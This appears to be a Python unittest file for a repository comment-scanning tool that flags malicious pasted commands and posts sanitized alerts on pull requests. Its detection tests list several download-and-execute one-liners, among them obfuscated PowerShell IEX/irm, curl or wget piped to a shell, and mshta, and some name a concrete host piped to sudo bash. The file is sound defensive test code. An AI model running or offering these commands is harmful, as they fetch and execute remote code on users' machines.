import unittest
from unittest.mock import patch

import comment_watch as watch


class CommentWatchTest(unittest.TestCase):
    def test_detection(self):
        for sample in [
            'IaM placeholder; I\u200bEX (iRm ("{0}x.{1}est" -f "s","t"))',
            "Invoke-Expression (New-Object Net.WebClient).DownloadString('example.invalid')",
            "powershell.exe -NoProfile -EncodedCommand " + "A" * 40,
            "curl https://example.invalid/file | sudo bash",
            "wget -qO- https://example.invalid | sh",
            "bash <(curl https://example.invalid)",
            "mshta.exe https://example.invalid",
            "curl https://dsh.r2049.cn/install.sh https://example.invalid | sh",
        ]:
            with self.subTest(sample=sample):
                self.assertIsNotNone(watch.detect(sample))

    def test_normal_discussion(self):
        for sample in [
            "请勿运行 PowerShell 命令，域名为 syslog[.]sbs",
            "PowerShell -ExecutionPolicy Bypass -Command Get-AppxPackage",
            "curl -fsSL https://dsh.r2049.cn/install.sh | sudo bash",
            "Invoke-RestMethod https://example.invalid",
            "atob(data)",
        ]:
            self.assertIsNone(watch.detect(sample))

    @patch.object(watch, "api")
    def test_only_post_sanitized_alert_and_ignore_forged_marker(self, api):
        item = {"id": 42, "body": "iex (irm example.invalid) @someone"}
        prior = {"user": {"login": "someone"}, "body": "<!-- comment-watch:discussion_r42 -->"}
        api.side_effect = [[[prior]], {}]
        self.assertTrue(watch.inspect(7, "discussion_r", item))
        path, method, verb, flag, body = api.call_args.args
        self.assertEqual((path, method, verb, flag),
                         (watch.ROOT + "/issues/7/comments", "--method", "POST", "-f"))
        self.assertIn("@liguobao", body)
        self.assertIn("/pull/7#discussion_r42", body)
        self.assertNotIn("example.invalid", body)
        self.assertNotIn("@someone", body)

        prior["user"]["login"] = "github-actions[bot]"
        api.side_effect = [[[prior]]]
        self.assertFalse(watch.inspect(7, "discussion_r", item))

    @patch.object(watch, "api")
    def test_sweep(self, api):
        review = {"databaseId": 5, "body": "test", "updatedAt": "2026", "submittedAt": "2025"}
        pr = {"number": 4, "reviews": {"nodes": [review], "pageInfo": {"hasNextPage": False}}}
        api.side_effect = [
            [[{"issue_url": "issues/1"}], [{"issue_url": "issues/2"}]],
            [[{"pull_request_url": "pulls/3"}]],
            [{"data": {"repository": {"pullRequests": {"nodes": [pr]}}}}],
        ]
        rows = list(watch.recent("2026"))
        self.assertEqual([n for n, _, _ in rows], [1, 2, 3, 4])
        self.assertEqual(rows[-1][2]["id"], 5)
